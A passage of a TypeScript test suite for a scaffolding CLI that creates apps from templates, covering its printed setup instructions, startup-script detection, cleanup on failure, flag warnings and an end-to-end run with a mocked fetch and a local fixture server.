    '  # then installs dependencies, migrates and initializes the database and starts the dev server.',
    '  # Needs Node 24, Yarn 4 (corepack enable) and a running Docker engine. Safe to re-run: data and .env are kept.',
    '',
    'Using your own PostgreSQL, Redis and Meilisearch instead of Docker:',
  ]
  const noInfra = [
    '  # Point DATABASE_URL (and Redis/Meilisearch settings) at your services, then:',
    '  yarn setup --no-infra',
    '  # Makes no Docker calls and keeps your URLs',
  ]
  assert.deepEqual(nextStepsLines({ startup: 'infra', hasDockerCompose: true, envKeys: NEXT_STEPS_KEYS }), [
    'Next steps:', '', '  cd my-app', ...ENV_COPY, ...KEY_LINES, ...setup, ...noInfra, ...FOOTER_LINES,
  ])
  assert.deepEqual(nextStepsLines({ startup: 'infra', hasDockerCompose: true }), [
    'Next steps:', '', '  cd my-app', ...setup, ...ENV_COPY, ...noInfra, ...FOOTER_LINES,
  ])
})

test('next steps for a setup that expects running services start them first, then run yarn setup', () => {
  const setup = ['  yarn setup', '  # Installs dependencies, migrates and initializes the database and starts the dev server.']
  const compose = ['  docker compose up -d', "  # Starts PostgreSQL, Redis and Meilisearch from the app's Docker Compose file."]
  const ownServices = ['  # Start PostgreSQL, Redis and Meilisearch and point DATABASE_URL (and Redis/Meilisearch settings) in .env at them, then:']
  assert.deepEqual(nextStepsLines({ startup: 'setup', hasDockerCompose: true, envKeys: NEXT_STEPS_KEYS }), [
    'Next steps:', '', '  cd my-app', ...ENV_COPY, ...KEY_LINES, ...compose, ...setup, ...FOOTER_LINES,
  ])
  assert.deepEqual(nextStepsLines({ startup: 'setup', hasDockerCompose: true }), [
    'Next steps:', '', '  cd my-app', ...ENV_COPY, ...compose, ...setup, ...FOOTER_LINES,
  ])
  assert.deepEqual(nextStepsLines({ startup: 'setup', hasDockerCompose: false }), [
    'Next steps:', '', '  cd my-app', ...ENV_COPY, ...ownServices, ...setup, ...FOOTER_LINES,
  ])
})

test('the template step reads the startup kind from the created app scripts and its compose file', async () => {
  const withScripts = (scripts: Record<string, string>) => appPackageJson('0.10.0', { scripts })
  const infra = await runTemplateStep('crm', { 'package.json': withScripts({ setup: 'node ./scripts/setup.mjs', 'infra:up': 'node ./scripts/infra.mjs up' }), 'docker-compose.yml': 'services: {}\n' }, [npmRoute('0.10.0')])
  assert.deepEqual([infra.result.startup, infra.result.hasDockerCompose], ['infra', true])
  const setupOnly = await runTemplateStep('crm', { 'package.json': withScripts({ setup: 'node ./scripts/setup.mjs' }) }, [npmRoute('0.10.0')])
  assert.deepEqual([setupOnly.result.startup, setupOnly.result.hasDockerCompose], ['setup', false])
  const manual = await runTemplateStep('crm', { 'package.json': withScripts({ dev: 'mercato dev' }) }, [npmRoute('0.10.0')])
  assert.equal(manual.result.startup, 'manual')

  const dir = scratchDir()
  writeFileSync(join(dir, 'package.json'), '{"scripts": {"setup": 1}}')
  assert.equal(detectTemplateStartup(dir), 'manual', 'a non-string setup script is not runnable')
  writeFileSync(join(dir, 'package.json'), '{"scripts": ')
  assert.equal(detectTemplateStartup(dir), 'manual', 'an unparsable package.json counts as manual')
  writeFileSync(join(dir, 'package.json'), '\uFEFF{"scripts": {"setup": "node ./scripts/setup.mjs", "infra:up": "node ./scripts/infra.mjs up"}}')
  assert.equal(detectTemplateStartup(dir), 'infra', 'a BOM does not hide the scripts')
})

// Cleanup and flags in main

test('main removes the target directory when finalizing fails', async () => {
  for (const [files, pattern] of [
    [{ 'README.md': '# no package.json\n' }, /has no package\.json at its root/],
    [{ 'package.json': '{"name": ' }, /package\.json of the app template is not valid JSON/],
  ] as const) {
    const archive = await createGitHubStyleTarball(files)
    const { fetchImpl } = mockFetch(indexRoute(), npmRoute('0.10.0'), tarballRoute('acme/crm-template', SHA_VERIFIED, () => new Response(archive)))
    const cwd = scratchDir()
    await assert.rejects(runMain(['crm-app', '--template', 'crm', '--no-init-git'], fetchImpl, cwd), pattern)
    assert.deepEqual(readdirSync(cwd), [], 'the target directory is removed')
  }
})

test('main never touches an existing target directory', async () => {
  const cwd = scratchDir()
  mkdirSync(join(cwd, 'crm-app'))
  writeFileSync(join(cwd, 'crm-app', 'keep.txt'), 'mine')
  const { fetchImpl, requests } = mockFetch(indexRoute())
  await assert.rejects(runMain(['crm-app', '--template', 'crm', '--no-init-git'], fetchImpl, cwd), /Directory "crm-app" already exists/)
  assert.deepEqual(requests, [])
  assert.equal(readFileSync(join(cwd, 'crm-app', 'keep.txt'), 'utf8'), 'mine')
})

test('main warns that --registry and --verdaccio do not apply to an app template, and not for --app-url', async () => {
  const yarnrc = 'nodeLinker: node-modules\nnpmScopes:\n  open-mercato:\n    npmRegistryServer: "https://registry.npmjs.org"\n'
  const archive = await createGitHubStyleTarball({ 'package.json': appPackageJson(), '.yarnrc.yml': yarnrc })
  const warning = '--registry and --verdaccio do not apply to app templates. The app keeps the registry settings of its own .yarnrc.yml.'

  for (const flags of [['--registry', 'http://localhost:4873'], ['--verdaccio']]) {
    const { fetchImpl } = mockFetch(indexRoute(), npmRoute('0.10.0'), tarballRoute('acme/crm-template', SHA_VERIFIED, () => new Response(archive)))
    const { cwd, output } = await runMain(['crm-app', '--template', 'crm', ...flags, '--no-init-git'], fetchImpl)
    assert.ok(output.includes(warning), flags.join(' '))
    assert.equal(readFileSync(join(cwd, 'crm-app', '.yarnrc.yml'), 'utf8'), yarnrc, 'the snapshot keeps its registry')
  }

  const { fetchImpl } = mockFetch(repoRoute('agency/shop'), tarballRoute('agency/shop', 'main', () => new Response(archive)))
  const { output } = await runMain(['shop-app', '--app-url', 'https://github.com/agency/shop', '--registry', 'http://localhost:4873', '--no-init-git'], fetchImpl)
  assert.ok(!output.includes(warning), 'no warning for --app-url')
  assert.ok(output.some((line) => line.includes('Imported ready apps are copied as raw source snapshots.')), '--app-url next steps unchanged')
})

test('main prints the template next steps with the declared env keys after a successful import', async () => {
  const archive = await createGitHubStyleTarball({
    'package.json': appPackageJson(),
    '.env.example': 'OPENAI_API_KEY=\n',
    'mercato-template.json': JSON.stringify({ schema: 1, env: [{ name: 'OPENAI_API_KEY', description: 'Used by the AI assistant.' }] }),
  })
  const { fetchImpl } = mockFetch(indexRoute(), npmRoute('0.10.0'), tarballRoute('acme/crm-template', SHA_VERIFIED, () => new Response(archive)))
  const { output } = await runMain(['crm-app', '--template', 'crm', '--no-init-git'], fetchImpl)
  const start = output.indexOf('Next steps:')
  assert.deepEqual(output.slice(start, start + 10), [
    'Next steps:',
    '',
    '  cd crm-app',
    ...ENV_COPY,
    '  # Fill in the keys this template declares:',
    '  #   OPENAI_API_KEY  Used by the AI assistant.',
    '  yarn install',
    '  yarn initialize',
    '  yarn dev',
  ])
  assert.ok(!output.some((line) => line.includes('Imported ready apps are copied as raw source snapshots.')))
})

// End to end

test('the CLI creates an app from a template end to end with a mocked fetch', async () => {
  const archive = await createGitHubStyleTarball({
    'package.json': appPackageJson('0.9.4'),
    'yarn.lock': lockfile('0.9.4'),
    '.env.example': 'DATABASE_URL=\n',
    'mercato-template.json': JSON.stringify({ schema: 1, env: [{ name: 'OPENAI_API_KEY', description: 'Used by the AI assistant.' }] }),
    'src/modules.ts': 'export const enabledModules = []\n',
  })
  const root = scratchDir('om-templates-cli-')
  const mockPath = join(root, 'mock-fetch.mjs')
  writeFileSync(mockPath, `
const index = ${JSON.stringify(JSON.stringify(FIXTURE))}
const archive = Uint8Array.from(Buffer.from('${Buffer.from(archive).toString('base64')}', 'base64'))
const json = (body, status = 200) => new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } })
globalThis.fetch = async (input) => {
  const url = String(input)
  if (url === ${JSON.stringify(DEFAULT_TEMPLATES_URL)}) return new Response(index, { status: 200 })
  if (url === ${JSON.stringify(NPM_CORE_DIST_TAGS_URL)}) return json({ latest: '0.10.2' })
  if (url === ${JSON.stringify(`${API}/repos/acme/crm-template/tarball/${SHA_VERIFIED}`)}) return new Response(archive)
  return json({ message: 'Not Found' }, 404)
}
`)
  const packageRoot = join(__dirname, '..', '..', '..')
  const result = spawnSync(
    process.execPath,
    ['--import', 'tsx', '--import', pathToFileURL(mockPath).href, join(packageRoot, 'src', 'index.ts'), join(root, 'my-crm'), '--template', 'crm', '--no-init-git'],
    { cwd: packageRoot, encoding: 'utf8', env: { ...process.env, GITHUB_TOKEN: '', OM_TEMPLATES_URL: '', OM_CREATE_APP_GITHUB_API_BASE_URL: '' } },
  )
  assert.equal(result.status, 0, `stdout:\n${result.stdout}\nstderr:\n${result.stderr}`)
  const stdout = stripAnsi(result.stdout)
  assert.match(stdout, new RegExp(`Template: acme/crm-template@${SHA_VERIFIED} \\(verified\\)`))
  assert.doesNotMatch(stdout, /Built on Open Mercato|Could not check/, 'the verified facts (0.10) apply, not the 0.9 lockfile')
  assert.match(stdout, /Success! Created my-crm/)
  assert.match(stdout, /#   OPENAI_API_KEY {2}Used by the AI assistant\./)
  const appDir = join(root, 'my-crm')
  const pkg = JSON.parse(readFileSync(join(appDir, 'package.json'), 'utf8'))
  assert.equal(pkg.name, 'my-crm')
  assert.deepEqual(pkg.openMercatoTemplate, { repo: 'acme/crm-template', ref: 'main', sha: SHA_VERIFIED })
  assert.equal(existsSync(join(appDir, 'mercato-template.json')), false)
  assert.equal(readFileSync(join(appDir, 'src', 'modules.ts'), 'utf8'), 'export const enabledModules = []\n')
  assert.equal(existsSync(join(appDir, 'AGENTS.md')), false, 'no agentic setup')
})

test('CLI template errors exit cleanly with exitCode 1 instead of calling process.exit(1) (#9268)', async () => {
  const packageRoot = join(__dirname, '..', '..', '..')
  const binSource = readFileSync(join(packageRoot, 'bin', 'create-mercato-app'), 'utf8')
  const indexSource = readFileSync(join(packageRoot, 'src', 'index.ts'), 'utf8')
  assert.doesNotMatch(binSource, /\bprocess\.exit\s*\(/, 'bin/create-mercato-app must use process.exitCode so libuv/undici handles drain cleanly on Windows')
  assert.doesNotMatch(indexSource, /\bprocess\.exit\s*\(/, 'src/index.ts must use process.exitCode instead of hard process.exit(1)')

  let servedCount = 0
  const server = createServer((_req, res) => {
    servedCount += 1
    res.writeHead(200, { 'content-type': 'application/json', connection: 'close' })
    res.end(JSON.stringify(FIXTURE))
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()))
  const address = server.address()
  assert.ok(address && typeof address === 'object')
  const templatesUrl = `http://127.0.0.1:${address.port}/templates.json`
  const root = scratchDir('om-templates-exit-')
  const runCli = (args: string[]) =>
    new Promise<{ status: number | null; signal: NodeJS.Signals | null; stdout: string; stderr: string }>((resolve, reject) => {
      const child = spawn(process.execPath, args, {
        cwd: packageRoot,
        env: { ...process.env, GITHUB_TOKEN: '', OM_TEMPLATES_URL: templatesUrl },
        stdio: ['ignore', 'pipe', 'pipe'],
      })
      let stdout = ''
      let stderr = ''
      child.stdout.setEncoding('utf8')
      child.stderr.setEncoding('utf8')
      child.stdout.on('data', (chunk: string) => { stdout += chunk })
      child.stderr.on('data', (chunk: string) => { stderr += chunk })
      child.on('error', reject)
      child.on('close', (status, signal) => resolve({ status, signal, stdout, stderr }))
    })
  try {
    const cases = [
      { slug: 'unknown-slug', expectedError: /unknown template|not found|no template/i },
      { slug: 'prm', expectedError: /no license yet|hold|unavailable/i },
    ]
    for (const { slug, expectedError } of cases) {
      const result = await runCli([
        '--import', 'tsx', join(packageRoot, 'src', 'index.ts'),
        join(root, `app-${slug}`), '--template', slug, '--no-init-git',
      ])
      assert.equal(result.status, 1, `expected exit code 1 for --template ${slug}, got ${result.status}\nstderr:\n${result.stderr}`)
      assert.equal(result.signal, null, `expected clean exit without signal for --template ${slug}`)
      assert.match(result.stderr, expectedError, `expected distinct template error for --template ${slug}\nstderr:\n${result.stderr}`)
      assert.doesNotMatch(result.stderr, /UV_HANDLE_CLOSING|Assertion failed|timed out|could not reach/i)
    }
    assert.ok(servedCount >= cases.length, `expected fixture server to answer at least ${cases.length} requests, got ${servedCount}`)
  } finally {
    server.closeAllConnections?.()
    await new Promise<void>((resolve) => server.close(() => resolve()))
  }
})
